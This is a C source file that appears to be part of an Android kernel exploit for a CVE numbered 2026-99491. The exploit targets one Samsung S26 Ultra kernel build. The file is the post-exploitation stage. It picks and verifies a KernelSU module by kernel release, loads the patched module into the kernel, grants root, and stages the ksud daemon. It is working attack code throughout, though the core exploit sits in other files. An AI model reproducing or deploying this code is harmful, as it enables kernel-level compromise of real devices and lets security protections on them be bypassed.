/*
 * CVE-2026-99491 endgame adapter.
 *
 * The exploit itself only needs CAP_SYS_MODULE in the victim.  This file
 * keeps the 99491-specific parts (profile release gate, module selection by
 * release, paths under /data/local/tmp/99491-*) and delegates the shared
 * KernelSU endgame to ksu_endgame.c: manager discovery, SHA-256 pin, ko_patch,
 * module load, GRANT_ROOT, ksud install, feature policy, and the final su /
 * enforcing checks.
 *
 * Nothing here is embedded: the module, ko-syms table and ksud are staged
 * beside the binary (or overridable with CVE99491_MODULE / CVE99491_SYMS /
 * CVE99491_KSUD_STAGE).
 */
#define _GNU_SOURCE
#include <errno.h>
#include <fcntl.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/stat.h>
#include <sys/utsname.h>
#include <unistd.h>

#include "runtime99491.h"
#include "ksu_endgame.h"

#define KREL_S26U_DEFAULT "6.12.69-android16-6-pef2bbf9-abogkiS947BXXU7ZZLC-4k"
/* 6.12 / 6.6 devices keep the upstream OneSU module; 6.1 kernels use the
 * rebuilt module with the RKP far-jump veneer (see build-lkm.yml). */
#define MODULE_SHA256 \
    "0a45fdd0e95a3bbf7776a6e404dfd4d736590ed6ef9e3b817696802839215ec2"
#define MODULE_SHA256_6_1 \
    "00a4cd9a77cd3ad7089739baf646328f2b3e4e6a750aa72715f5631b2e81a6d2"

#define KO_PATCHED "/data/local/tmp/99491-ksu-patched.ko"
#define KSUD_STAGE "/data/local/tmp/99491-ksud"

extern unsigned long long g_slide;

static int self_dir(char *out, size_t cap)
{
    ssize_t n = readlink("/proc/self/exe", out, cap - 1);
    char *slash;

    if (n <= 0)
        return -1;
    out[n] = 0;
    slash = strrchr(out, '/');
    if (!slash)
        return -1;
    *slash = 0;
    return 0;
}

static const char *pick_file(const char *env, const char *dir,
                             const char *name, char *buf, size_t cap)
{
    const char *e = env && *env ? getenv(env) : NULL;

    if (e && access(e, R_OK) == 0)
        return e;
    if (dir && *dir) {
        snprintf(buf, cap, "%s/%s", dir, name);
        if (access(buf, R_OK) == 0)
            return buf;
    }
    snprintf(buf, cap, "/data/local/tmp/99491/%s", name);
    if (access(buf, R_OK) == 0)
        return buf;
    return NULL;
}

int ksu_materialize(void)
{
    struct utsname u;
    char dir[512];
    char modbuf[1024], symbuf[1024];
    const char *module, *syms;
    const char *want_pkg, *want_lib;
    int want_appid = 0;
    const char *ksud;
    struct ksu_endgame_config cfg;

    s26u_profile_init();
    if (uname(&u) != 0) {
        printf("[-] uname failed\n");
        return -1;
    }
    const char *want_rel = g_prof.release[0] ? g_prof.release : KREL_S26U_DEFAULT;
    if (strcmp(u.release, want_rel) != 0) {
        printf("[-] unsupported kernel release: %s\n", u.release);
        printf("[-] this port is gated to %s\n", want_rel);
        return -1;
    }

    if (self_dir(dir, sizeof(dir)) != 0)
        dir[0] = 0;
    module = pick_file("CVE99491_MODULE", dir, "ksu_module.bin", modbuf,
                       sizeof(modbuf));
    syms = pick_file("CVE99491_SYMS", dir, "ko-syms.txt", symbuf,
                     sizeof(symbuf));
    if (!module || !syms) {
        printf("[-] stage ksu_module.bin and ko-syms.txt beside the binary\n");
        return -1;
    }

    want_pkg = getenv("CVE99491_MANAGER");
    if (!want_pkg || !*want_pkg)
        want_pkg = getenv("CVE_KSU_MANAGER");
    want_lib = getenv("CVE_KSU_MANAGER_LIB");
    {
        const char *ae = getenv("CVE_KSU_MANAGER_APPID");

        if (ae && *ae)
            want_appid = atoi(ae);
    }
    ksud = getenv("CVE99491_KSUD_STAGE");
    if (!ksud || !*ksud)
        ksud = KSUD_STAGE;

    cfg.module = module;
    cfg.module_sha256 = !strncmp(want_rel, "6.1.", 4) ? MODULE_SHA256_6_1
                                                      : MODULE_SHA256;
    cfg.syms = syms;
    cfg.release = want_rel;
    cfg.patched = KO_PATCHED;
    cfg.ksud = ksud;
    cfg.manager_pkg = want_pkg && *want_pkg ? want_pkg : NULL;
    cfg.manager_lib = want_lib && *want_lib ? want_lib : NULL;
    cfg.manager_appid = want_appid;
    cfg.slide = g_slide;
    cfg.disable_modules = 0;

    setenv("CVE99491_KSUD_STAGE", ksud, 1);
    return ksu_endgame_materialize(&cfg);
}

int ksu_load_module_child(void)
{
    const char *path = getenv("CVE_KSU_PATCHED");
    int rc;

    if (!path || !*path) {
        printf("[-] CVE_KSU_PATCHED missing\n");
        return -1;
    }
    rc = ksu_endgame_load_module(path);
    if (rc != 0)
        return -1;
    if (ksu_endgame_grant_root() == 0 && geteuid() == 0) {
        int sr = ksu_endgame_stage_install();

        printf("[ksu] child stage rc=%d\n", sr);
    } else {
        printf("[ksu] child GRANT_ROOT skipped (uid=%d euid=%d); parent will continue via su/module path\n",
               (int)getuid(), (int)geteuid());
    }
    return 0;
}

int ksu_finish(void)
{
    return ksu_endgame_finish();
}
